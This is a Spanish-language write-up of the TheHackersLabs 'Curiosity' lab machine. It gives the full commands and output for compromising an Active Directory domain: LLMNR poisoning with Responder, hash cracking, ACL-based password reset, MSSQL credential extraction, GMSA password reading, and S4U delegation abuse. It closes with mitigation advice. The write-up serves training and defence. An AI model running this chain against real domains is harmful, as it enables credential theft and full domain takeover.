---
title: "TheHackersLabs: Curiosity"
cover: "/images/writeups/Curiosity/cover.png"
date: 2026-10-15T13:30:00+02:00
draft: false
description: "Compromiso completo del dominio HACKME.THL partiendo de cero credenciales: captura de un hash NTLMv2 mediante LLMNR/NBT-NS Poisoning contra peticiones de un recurso SQL inexistente, crackeo de una contraseña estacional, abuso de una ACL mal delegada (ForceChangePassword/GenericWrite del grupo IT Admins) para tomar la cuenta dba_adm, extracción de credenciales almacenadas en una base de datos MSSQL, lectura del password de una cuenta GMSA y escalada final a administrador mediante S4U2self/S4U2Proxy abusando de la delegación restringida configurada en el dominio."
plataforma: "The Hackers Labs"
tags: ["thehackerslabs", "active-directory", "llmnr-poisoning", "acl-abuse", "gmsa", "constrained-delegation", "s4u", "mssql"]
categories: ["writeups"]
sistema: ["windows","active-directory"]
dificultad: "profesional"
---

*La máquina Curiosity de TheHackersLabs encadena una sucesión de descuidos de configuración típicos de un dominio que ha crecido sin auditoría: la resolución de nombres heredada (LLMNR/NBT-NS) sigue habilitada mientras un usuario intenta conectarse una y otra vez a un servidor SQL que ya no existe, un grupo de soporte (IT Admins) acumula permisos de escritura y reseteo de contraseña sobre cuentas privilegiadas, una instancia MSSQL guarda credenciales de servicio como un simple hash MD5 crackeable con listas filtradas, y una cuenta de servicio gestionada (GMSA) es legible por usuarios de bajo privilegio mientras el dominio mantiene delegación restringida hacia servicios críticos. El resultado es una cadena que parte de cero credenciales y termina con un ticket Kerberos forjado como administrator, sin haber explotado ninguna vulnerabilidad de software: solo mala configuración acumulada.*

Dominio: `hackme.thl`. DC: `DC.hackme.thl` (`192.168.56.8`). IP atacante: `192.168.56.3`. Las contraseñas y hashes descubiertos durante el ataque, así como las flags, se muestran ofuscados para no facilitar la resolución directa a terceros; el objetivo de este artículo es documentar la metodología, no las respuestas.

## Reconocimiento — Descubrimiento de host y escaneo de puertos

Barrido de red para localizar el objetivo dentro del segmento:

<pre class="term-log">
<span class="cmd">$ nmap -sN 192.168.56.0/24</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 10:09 +0200
Nmap scan report for 192.168.56.1
Host is up (0.00044s latency).
All 1000 scanned ports on 192.168.56.1 are in ignored states.
MAC Address: 0A:00:27:00:00:39 (Unknown)
Nmap scan report for 192.168.56.2
Host is up (0.00010s latency).
All 1000 scanned ports on 192.168.56.2 are in ignored states.
Not shown: 1000 closed tcp ports (reset)
MAC Address: 08:00:27:C4:3F:92 (Oracle VirtualBox virtual NIC)
<span class="hl">Nmap scan report for 192.168.56.8
Host is up (0.00047s latency).
MAC Address: 08:00:27:9B:CA:B9 (Oracle VirtualBox virtual NIC)</span>
</pre>

Con el objetivo identificado (`192.168.56.8`), se ejecuta un escaneo completo de puertos TCP con detección de servicio, versión y scripts por defecto:

<pre class="term-log">
<span class="cmd">$ nmap -sSV -A -p- --open -n 192.168.56.8</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 10:13 +0200
Nmap scan report for 192.168.56.8
Host is up (0.00060s latency).
Not shown: 65465 closed tcp ports (reset), 46 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
<span class="hl">53/tcp    open  domain        Simple DNS Plus</span>
<span class="hl">88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-10-15 08:13:30Z)</span>
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
<span class="hl">389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: hackme.thl, Site: Default-First-Site-Name)</span>
<span class="hl">445/tcp   open  microsoft-ds?</span>
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hackme.thl, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hackme.thl, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hackme.thl, Site: Default-First-Site-Name)
<span class="hl">5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)</span>
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664/tcp open  msrpc         Microsoft Windows RPC
[...]
MAC Address: 08:00:27:9B:CA:B9 (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Microsoft Windows 2016|2019
OS details: Microsoft Windows Server 2016 or Server 2019
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2016

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_nbstat: NetBIOS name: DC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:9b:ca:b9 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 83.00 seconds
</pre>

Puertos característicos de un controlador de dominio: DNS, Kerberos, LDAP/LDAPS/GC (389/636/3268/3269), SMB firmado y obligatorio, y WinRM (5985). El hostname `DC` y el dominio `hackme.thl` quedan confirmados por el certificado LDAPS y el `nbstat`. Se añade la resolución al fichero de hosts:

<pre class="term-log">
<span class="cmd">$ echo '192.168.56.8 hackme.thl DC.hackme.thl' | sudo tee -a /etc/hosts</span>
192.168.56.8 hackme.thl DC.hackme.thl
</pre>

Se comprueba el acceso anónimo por SMB y, sobre todo, se sondea la superficie UDP de resolución de nombres, determinante para la fase de acceso inicial:

<pre class="term-log">
<span class="cmd">$ nxc smb 192.168.56.8</span>
SMB         192.168.56.8    445    DC               [*] Windows 10 / Server 2016 Build 14393 x64 (name:DC) (domain:hackme.thl) (signing:True) (SMBv1:None) (Null Auth:True)
</pre>

<pre class="term-log">
<span class="cmd">$ nmap -sU -p 137,5353,5355 --reason 192.168.56.8</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 10:17 +0200
Nmap scan report for hackme.thl (192.168.56.8)
Host is up, received arp-response (0.00049s latency).

PORT     STATE         SERVICE    REASON
<span class="hl">137/udp  open          netbios-ns udp-response ttl 128</span>
5353/udp open|filtered zeroconf   no-response
<span class="hl">5355/udp open|filtered llmnr      no-response</span>
MAC Address: 08:00:27:9B:CA:B9 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 1.39 seconds
</pre>

NetBIOS Name Service responde y los puertos de mDNS/LLMNR aparecen abiertos o filtrados: la máquina sigue emitiendo resoluciones de nombres multicast, la superficie de ataque clásica para envenenamiento.

## Acceso inicial — LLMNR/NBT-NS Poisoning

Con Responder a la escucha en el segmento, se captura en segundos tráfico de autenticación: la máquina víctima intenta resolver repetidamente el nombre `SQLserver`, un recurso que ya no existe en el dominio, y cada intento fallido de resolución LLMNR/NBT-NS es contestado por el atacante:

<pre class="term-log">
<span class="cmd">$ sudo responder -I eth0</span>
[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
[+] Generic Options:
    Responder NIC              [eth0]
    Responder IP               [192.168.56.3]
[*] Version: Responder 3.2.2.0

[+] Listening for events...

[*] [NBT-NS] Poisoned answer sent to 192.168.56.8 for name SQLSERVER (service: File Server)
[*] [LLMNR]  Poisoned answer sent to 192.168.56.8 for name SQLserver
[*] [LLMNR]  Poisoned answer sent to 192.168.56.8 for name SQLserver
<span class="hl">[SMB] NTLMv2-SSP Client   : fe80::4043:689c:62a:f370
[SMB] NTLMv2-SSP Username : hackme\jdoe
[SMB] NTLMv2-SSP Hash     : jdoe::hackme:85a1bee317b67b0e:A75247D95FB145D375B4FBFBF31CBB16[...]</span>
</pre>

El hash NTLMv2 del usuario `jdoe` cae sin interacción alguna. Se guarda y se intenta crackear; dado que el nombre solicitado era `SQLserver` y el dominio parece tener política de contraseñas temáticas, se prueba primero con un diccionario de estaciones del año:

<pre class="term-log">
<span class="cmd">$ echo 'jdoe::hackme:85a1bee317b67b0e:A75247D95FB145D375B4FBFBF31CBB16[...]' > jdoe_hash</span>
</pre>

<pre class="term-log">
<span class="cmd">$ john --format=netntlmv2 --wordlist=/usr/share/seclists/Passwords/seasons.txt jdoe_hash</span>
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
<span class="hl-green">$pr1n[...]         (jdoe)</span>
1g 0:00:00:00 DONE (2026-10-15 10:22) 50.00g/s 102400p/s 102400c/s 102400C/s $pr1ng..f4ll2021@
Use the "--show --format=netntlmv2" options to display the cracked passwords reliably
Session completed.
</pre>

Contraseña de `jdoe` obtenida (ofuscada). Se valida primero por SMB y luego contra WinRM:

<pre class="term-log">
<span class="cmd">$ nxc smb 192.168.56.8 -d hackme.thl -u 'jdoe' -p '$pr1n[...]'</span>
SMB         192.168.56.8    445    DC               [*] Windows 10 / Server 2016 Build 14393 x64 (name:DC) (domain:hackme.thl) (signing:True) (SMBv1:None) (Null Auth:True)
<span class="hl-green">SMB         192.168.56.8    445    DC               [+] hackme.thl\jdoe:$pr1n[...]</span>
</pre>

<pre class="term-log">
<span class="cmd">$ nxc winrm 192.168.56.8 -d hackme.thl -u 'jdoe' -p '$pr1n[...]'</span>
WINRM       192.168.56.8    5985   DC               [*] Windows 10 / Server 2016 Build 14393 (name:DC) (domain:hackme.thl) 
<span class="hl-green">WINRM       192.168.56.8    5985   DC               [+] hackme.thl\jdoe:$pr1n[...] (Pwn3d!)</span>
</pre>

`jdoe` tiene acceso WinRM. Se abre sesión interactiva y se enumeran sus grupos:

<pre class="term-log">
<span class="cmd">$ evil-winrm -i 192.168.56.8 -u 'jdoe' -p '$pr1n[...]'</span>

Evil-WinRM shell v3.9

Info: Establishing connection to remote endpoint
<span class="cmd">*Evil-WinRM* PS C:\Users\jdoe\Documents> whoami /groups</span>

GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                            Attributes
=========================================== ================ ============================================== ==================================================
Everyone                                    Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access      Alias            S-1-5-32-574                                   Mandatory group, Enabled by default, Enabled group
<span class="hl">HACKME\IT Admins                            Group            S-1-5-21-1745355497-1117726267-3161739305-1123 Mandatory group, Enabled by default, Enabled group</span>
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
</pre>

La cuenta pertenece al grupo `HACKME\IT Admins`, detalle que marcará el siguiente paso. Se recupera la flag de usuario:

<pre class="term-log">
<span class="cmd">*Evil-WinRM* PS C:\Users\jdoe\Desktop> type user.txt</span>
<span class="hl-green">bd548d[...]</span>
</pre>

*(Flag ofuscada intencionadamente en este write-up.)*

## Movimiento lateral — Abuso de ACL (ForceChangePassword / GenericWrite)

Para mapear relaciones y permisos se lanza BloodHound Community Edition con las credenciales de `jdoe`. Destaca un detalle operativo: el reloj del Kali estaba desincronizado con el DC, por lo que la petición Kerberos inicial falló con `KRB_AP_ERR_SKEW` y la herramienta degradó a autenticación NTLM:

<pre class="term-log">
<span class="cmd">$ bloodhound-ce-python -d hackme.thl -u jdoe -p '$pr1n[...]' -dc DC.hackme.thl -ns 192.168.56.8 -c All --zip</span>
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: hackme.thl
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: DC.hackme.thl
INFO: Found 1 domains
INFO: Found 1 computers
INFO: Found 17 users
INFO: Found 67 groups
INFO: Found 6 ous
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC.hackme.thl
</pre>

Del JSON de usuarios se extraen las ACEs no heredadas (`IsInherited: false`) cuyo principal es el SID del grupo `IT Admins` (`S-1-5-21-1745355497-1117726267-3161739305-1123`):

<pre class="term-log">
<span class="cmd">$ jq --arg sid 'S-1-5-21-1745355497-1117726267-3161739305-1123' '
  .data[]
  | . as $usuario
  | .Aces[]?
  | select(.PrincipalSID == $sid)
  | {
      usuario: $usuario.Properties.samaccountname,
      permiso: .RightName,
      heredado: .IsInherited,
      sid_grupo: .PrincipalSID
    }
' 20261015111707_users.json</span>
<span class="hl">{
  "usuario": "dba_adm",
  "nombre": "DBA_ADM@HACKME.THL",
  "permiso": "ForceChangePassword",
  "heredado": false,
  "sid_grupo": "S-1-5-21-1745355497-1117726267-3161739305-1123"
}
{
  "usuario": "dba_adm",
  "nombre": "DBA_ADM@HACKME.THL",
  "permiso": "GenericWrite",
  "heredado": false,
  "sid_grupo": "S-1-5-21-1745355497-1117726267-3161739305-1123"
}</span>
</pre>

El grupo `IT Admins` —del que `jdoe` es miembro— tiene `ForceChangePassword` y `GenericWrite` sobre la cuenta `dba_adm`, cuyo nombre sugiere privilegio sobre las bases de datos. Basta con abusar del reseteo de contraseña para tomar la cuenta sin conocer la anterior:

<pre class="term-log">
<span class="cmd">$ impacket-changepasswd 'HACKME.THL/dba_adm@192.168.56.8' -newpass 'NewP[...]' -altuser 'jdoe' -altpass '$pr1n[...]' -reset</span>
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Setting the password of HACKME.THL\dba_adm as HACKME.THL\jdoe
[*] Connecting to DCE/RPC as HACKME.THL\jdoe
<span class="hl-green">[*] Password was changed successfully.</span>
[!] User no longer has valid AES keys for Kerberos, until they change their password again.
</pre>

Se valida el nuevo acceso y se confirma que `dba_adm` también entra por WinRM:

<pre class="term-log">
<span class="cmd">$ nxc winrm 192.168.56.8 -d hackme.thl -u 'dba_adm' -p 'NewP[...]'</span>
WINRM       192.168.56.8    5985   DC               [*] Windows 10 / Server 2016 Build 14393 (name:DC) (domain:hackme.thl) 
<span class="hl-green">WINRM       192.168.56.8    5985   DC               [+] hackme.thl\dba_adm:NewP[...] (Pwn3d!)</span>
</pre>

### Enumeración de MSSQL — Credenciales en claro en la base de datos

Como `dba_adm`, la vía natural es el propio SQL Server. Primero se localiza la instancia en el registro:

<pre class="term-log">
<span class="cmd">$ evil-winrm -i 192.168.56.8 -u 'dba_adm' -p 'NewP[...]'</span>

Evil-WinRM shell v3.9

Info: Establishing connection to remote endpoint
<span class="cmd">*Evil-WinRM* PS C:\Users\dba_adm\Documents> reg query "HKLM\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL"</span>

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL
<span class="hl">    SQLEXPRESS    REG_SZ    MSSQL15.SQLEXPRESS</span>
</pre>

Autenticación de Windows integrada (`sqlcmd -E`) con la identidad de `dba_adm`, que resulta ser un login de confianza para la instancia:

<pre class="term-log">
<span class="cmd">*Evil-WinRM* PS C:\Users\dba_adm\Documents> sqlcmd -E -S 'DC\SQLEXPRESS' -Q 'SELECT @@version;'</span>

Microsoft SQL Server 2019 (RTM) - 15.0.2000.5 (X64)
        Sep 24 2019 13:48:23
        Copyright (C) 2019 Microsoft Corporation
        Express Edition (64-bit) on Windows Server 2016 Datacenter 10.0 <X64> (Build 14393: ) (Hypervisor)

(1 rows affected)

<span class="cmd">*Evil-WinRM* PS C:\Users\dba_adm\Documents> sqlcmd -E -S 'DC\SQLEXPRESS' -Q 'SELECT name FROM sys.databases;'</span>
name
----------------------------------------------------------------
master
tempdb
model
msdb
<span class="hl">CredentialsDB</span>

(5 rows affected)

<span class="cmd">*Evil-WinRM* PS C:\Users\dba_adm\Documents> sqlcmd -E -S 'DC\SQLEXPRESS' -d CredentialsDB -Q 'SELECT * FROM dbo.Credentials;'</span>
ID          Username                                           Password
----------- -------------------------------------------------- ----------------------------------------------------------------------------------------------------
<span class="hl">          1 sqlsvc                                             23012244[...]</span>

(1 rows affected)
</pre>

La base de datos `CredentialsDB` expone una tabla `Credentials` con la cuenta de servicio `sqlsvc` y lo que parece un hash. Se identifica el tipo y se crackea con un diccionario de contraseñas filtradas:

<pre class="term-log">
<span class="cmd">$ printf '%s\n' '23012244[...]' > sqlsvc_hash</span>
</pre>

<pre class="term-log">
<span class="cmd">$ hash-identifier</span>
   #########################################################################
   #     __  __                     __           ______    _____           #
   #    /\ \/\/ \                   /\ \         /\__  _\  /\  _ `\         #
   #     \ \ \_\ \     __      ____ \ \ \___     \/_/\ \/  \ \ \/\ \        #
   #      \ \  _  \  /'__`\   / ,__\ \ \  _ `\      \ \ \   \ \ \ \ \       #
   #       \ \ \ \ \/\ \_\ \_/\__, `\ \ \ \ \ \      \_\ \__ \ \ \_\ \      #
   #        \ \_\ \_\ \___ \_\/\____/  \ \_\ \_\     /\_____\ \ \____/      #
   #         \/_/\/_/\/__/\/_/\/___/    \/_/\/_/     \/_____/  \/___/  v1.2 #
   #                                                             By Zion3R #
   #########################################################################
--------------------------------------------------
 HASH: 23012244[...]

Possible Hashs:
<span class="hl">[+] MD5</span>
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))
</pre>

<pre class="term-log">
<span class="cmd">$ john --format=Raw-MD5 --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/fortinet-2021_passwords.txt sqlsvc_hash</span>
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
<span class="hl-green">P@ssw[...]    (?)</span>
1g 0:00:00:00 DONE (2026-10-15 11:44) 50.00g/s 2726Kp/s 2726Kc/s 2726KC/s p@55w0rd..P0l1c14.2019
Session completed.
</pre>

Contraseña de `sqlsvc` recuperada (ofuscada). Se valida por SMB y WinRM:

<pre class="term-log">
<span class="cmd">$ nxc smb 192.168.56.8 -d hackme.thl -u 'sqlsvc' -p 'P@ssw[...]'</span>
SMB         192.168.56.8    445    DC               [*] Windows 10 / Server 2016 Build 14393 x64 (name:DC) (domain:hackme.thl) (signing:True) (SMBv1:None) (Null Auth:True)
<span class="hl-green">SMB         192.168.56.8    445    DC               [+] hackme.thl\sqlsvc:P@ssw[...]</span>

<span class="cmd">$ nxc winrm 192.168.56.8 -d hackme.thl -u 'sqlsvc' -p 'P@ssw[...]'</span>
WINRM       192.168.56.8    5985   DC               [*] Windows 10 / Server 2016 Build 14393 (name:DC) (domain:hackme.thl) 
<span class="hl-green">WINRM       192.168.56.8    5985   DC               [+] hackme.thl\sqlsvc:P@ssw[...] (Pwn3d!)</span>
</pre>

`sqlsvc` es la cuenta que gestionaba el acceso SQL y, como cuenta de servicio, tiene lecturas que un usuario normal no tiene. La escalada final nace de ahí.

## Escalada de privilegios — Password de GMSA y delegación restringida (S4U)

### Lectura del password de la cuenta gestionada GMSA_SVC$

Con las credenciales de `sqlsvc` se consultan los passwords de las cuentas de servicio gestionadas (GMSA), almacenados en el atributo `msDS-ManagedPassword` del controlador de dominio:

<pre class="term-log">
<span class="cmd">$ nxc ldap 192.168.56.8 -d hackme.thl -u 'sqlsvc' -p 'P@ssw[...]' --gmsa</span>
LDAP        192.168.56.8    389    DC               [*] Windows 10 / Server 2016 Build 14393 (name:DC) (domain:hackme.thl) (signing:None) (channel binding:Never) 
LDAP        192.168.56.8    389    DC               [+] hackme.thl\sqlsvc:P@ssw[...]
LDAP        192.168.56.8    389    DC               [*] Getting GMSA Passwords
<span class="hl-green">LDAP        192.168.56.8    389    DC               Account: GMSA_SVC$            NTLM: 43bd3999[...]     PrincipalsAllowedToReadPassword: GMSA_USERS</span>
</pre>

`sqlsvc` puede leer el password de la cuenta gestionada `GMSA_SVC$`, y de ella se extrae directamente su hash NTLM (ofuscado). Del volcado de BloodHound se extraen los SPNs de esa cuenta y el grupo autorizado a leer su password:

<pre class="term-log">
<span class="cmd">$ jq '
  .data[]
  | select((.Properties.samaccountname // "") | ascii_downcase == "gmsa_svc$")
  | {
      cuenta: .Properties.samaccountname,
      spns: .Properties.serviceprincipalnames,
      permisos: [
        .Aces[]?
        | select(.RightName == "ReadGMSAPassword")
        | { derecho: .RightName, principal_sid: .PrincipalSID, heredado: .IsInherited }
      ]
    }
' 20261015111707_users.json</span>
<span class="hl">{
  "cuenta": "GMSA_SVC$",
  "spns": [
    "www/GMSA_SVC.hackme.thl",
    "cifs/GMSA_SVC.hackme.thl",
    "http/GMSA_SVC.hackme.thl"
  ],
  "permisos": [
    {
      "derecho": "ReadGMSAPassword",
      "principal_sid": "HACKME.THL-S-1-5-32-544",
      "heredado": false
    },
    {
      "derecho": "ReadGMSAPassword",
      "principal_sid": "S-1-5-21-1745355497-1117726267-3161739305-1107",
      "heredado": false
    }
  ]
}</span>

<span class="cmd">$ jq '
  .data[]
  | select((.Properties.samaccountname // .Properties.name // "") | ascii_downcase | test("gmsa_users"))
  | { grupo: .Properties.name, miembros: .Members }
' 20261015111707_groups.json</span>
<span class="hl">{
  "grupo": "GMSA_USERS@HACKME.THL",
  "miembros": [
    {
      "ObjectIdentifier": "S-1-5-21-1745355497-1117726267-3161739305-1106",
      "ObjectType": "User"
    },
    {
      "ObjectIdentifier": "S-1-5-21-1745355497-1117726267-3161739305-1000",
      "ObjectType": "Computer"
    }
  ]
}</span>
</pre>

El SID `-1106` del grupo `GMSA_USERS` es precisamente `sqlsvc`, de modo que el diseño se confirma: la cuenta de servicio SQL pertenece al grupo autorizado a leer el password de la GMSA, y esa GMSA tiene SPNs sobre servicios web, CIFS y HTTP.

### Delegación restringida hacia el propio DC

Enumerando por LDAP los objetos de tipo equipo con delegación configurada (`msDS-AllowedToDelegateTo`), aparece el controlador de dominio:

<pre class="term-log">
<span class="cmd">$ ldapsearch -LLL -x -H ldap://192.168.56.8 -D 'sqlsvc@hackme.thl' -W -b 'DC=HACKME,DC=THL' '(&(objectCategory=computer)(msDS-AllowedToDelegateTo=*))' sAMAccountName userAccountControl msDS-AllowedToDelegateTo</span>
Enter LDAP Password: 
dn: CN=DC,OU=Domain Controllers,DC=hackme,DC=thl
<span class="hl">userAccountControl: 16785408</span>
sAMAccountName: DC$
[...]
<span class="hl">msDS-AllowedToDelegateTo: www/DC.hackme.thl
msDS-AllowedToDelegateTo: http/DC.hackme.thl
msDS-AllowedToDelegateTo: cifs/DC.hackme.thl</span>
</pre>

El `userAccountControl` `16785408` descompone como `WORKSTATION_TRUST_ACCOUNT (0x2000)` + `TRUSTED_TO_AUTH_FOR_DELEGATION (0x1000000)`: el dominio mantiene **delegación restringida con transición de protocolo** hacia los servicios `www`, `http` y `cifs` del propio DC. Combinando ese marco de delegación con el hash NTLM de `GMSA_SVC$` ya recuperado, se solicita un ticket de servicio suplantando a `administrator` (S4U2self + S4U2Proxy). El `faketime` evita repetir el problema de desincronización de reloj detectado con BloodHound:

<pre class="term-log">
<span class="cmd">$ faketime "$(ntpdate -q 192.168.56.8 | cut -d ' ' -f 1,2)" impacket-getST -spn 'cifs/DC.hackme.thl' -impersonate administrator -dc-ip 192.168.56.8 -hashes ':43bd3999[...]' -no-pass 'hackme.thl/GMSA_SVC$'</span>
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
<span class="hl-green">[*] Saving ticket in administrator@cifs_DC.hackme.thl@HACKME.THL.ccache</span>
</pre>

El ticket CIFS como `administrator` queda guardado. Se carga en la sesión Kerberos y se abre una shell contra el DC:

<pre class="term-log">
<span class="cmd">$ export KRB5CCNAME='administrator@cifs_DC.hackme.thl@HACKME.THL.ccache'</span>
</pre>

<pre class="term-log">
<span class="cmd">$ faketime "$(ntpdate -q 192.168.56.8 | cut -d ' ' -f 1,2)" impacket-wmiexec -k -no-pass 'administrator@DC.hackme.thl' -target-ip 192.168.56.8</span>
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
<span class="cmd">C:\>whoami</span>
<span class="hl-green">hackme\administrator</span>

<span class="cmd">C:\Users\Administrator\Desktop>type root.txt</span>
<span class="hl-green">24aff6[...]</span>
</pre>

*(Flag ofuscada intencionadamente en este write-up.)*

## Cadena de ataque resumida

| Fase | Vector | Usuario resultante |
|---|---|---|
| Acceso inicial | LLMNR/NBT-NS Poisoning (Responder) + crackeo de NTLMv2 | jdoe |
| Movimiento lateral | Abuso de ACL: ForceChangePassword/GenericWrite de IT Admins sobre dba_adm | dba_adm |
| Recolección de credenciales | MSSQL: CredentialsDB con hash MD5 de sqlsvc | sqlsvc |
| Escalada de privilegios | Lectura de password GMSA + S4U2self/S4U2Proxy (delegación restringida) | administrator |

## Conclusión

La cadena de compromiso de Curiosity parte de cero credenciales y llega al control total del dominio sin explotar una sola vulnerabilidad de software. La resolución de nombres multicast (LLMNR/NBT-NS) sigue activa mientras la víctima intenta conectarse en bucle a un servidor SQL inexistente, lo que entrega de forma pasiva el hash NTLMv2 de un usuario con acceso WinRM. Ese usuario pertenece a `IT Admins`, un grupo de soporte con `ForceChangePassword` y `GenericWrite` sobre la cuenta administradora de las bases de datos, un ejemplo clásico de delegación de soporte sin control. La instancia MSSQL, accesible con esa cuenta, almacena credenciales de servicio como un hash MD5 crackeable en segundos con listas filtradas, entregando `sqlsvc`. Esa cuenta pertenece al grupo autorizado a leer el password de una GMSA con SPNs de servicios críticos, y el dominio mantiene además delegación restringida con transición de protocolo hacia `www`, `http` y `cifs` en el DC: la combinación permite forjar vía S4U un ticket CIFS como `administrator` y cerrar el compromiso. Cada eslabón es independiente y trivialmente evitable; juntos, entregan el dominio.

## Recomendaciones de mitigación

**LLMNR/NBT-NS Poisoning**: deshabilitar LLMNR (GPO *Turn off Multicast Name Resolution*) y NBT-NS a nivel de adaptador de red, migrando la resolución exclusivamente a DNS interno. Corregir cualquier aplicación o acceso directo que referencie nombres de equipos inexistentes (`SQLserver`), que son los que generan el tráfico multicast envenenable. Consultar la [guía de Microsoft sobre la deshabilitación de LLMNR y NetBIOS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/networking/disable-netbios-over-tcp-ip).

**Contraseñas débiles y reutilizadas**: imponer políticas de complejidad y longitud reales; prohibir contraseñas temáticas o presentes en listas filtradas (`seasons.txt`, `fortinet-2021_passwords.txt`). Verificar la exposición de contraseñas del dominio contra listas de filtraciones con herramientas de auditoría de credenciales.

**Abuso de ACLs**: auditar periódicamente las DACL de objetos de AD con BloodHound, buscando ACEs no heredadas (`IsInherited: false`) que concedan `ForceChangePassword`, `GenericWrite`, `GenericAll` o `WriteDacl` a grupos de soporte como `IT Admins`. Restringir la delegación de tareas de soporte a acciones controladas (p. ej. `Help Desk` con cuarentena de reseteo) y aplicar el principio de mínimo privilegio. Consultar la [documentación de Microsoft sobre delegación de Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/delegation/).

**Credenciales en MSSQL**: no almacenar contraseñas en tablas de bases de datos, ni siquiera hasheadas con MD5; ese algoritmo está roto para fines de protección de contraseñas y se crackea de forma trivial. Migrar las cuentas de servicio a credenciales gestionadas (GMSA) sin dejar copias de seguridad en aplicaciones internas.

**GMSA y delegación restringida**: revisar `PrincipalsAllowedToReadPassword` de cada GMSA y limitarlo estrictamente a las cuentas que la consumen; una cuenta de servicio SQL de bajo privilegio dentro de `GMSA_USERS` convierte el password gestionado en material de escalada. Auditar la delegación configurada (`msDS-AllowedToDelegateTo`, `TRUSTED_TO_AUTH_FOR_DELEGATION`) y sustituir la delegación clásica por [delegación restringida basada en recursos (RBCD)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview) con la lista mínima de servicios, evitando siempre delegaciones hacia servicios sensibles del propio controlador de dominio.

## Certificado de máquina completada

![Certificado de finalización — Curiosity (The Hackers Labs)](/images/writeups/Curiosity/certificado-neotek-curiosity.png)
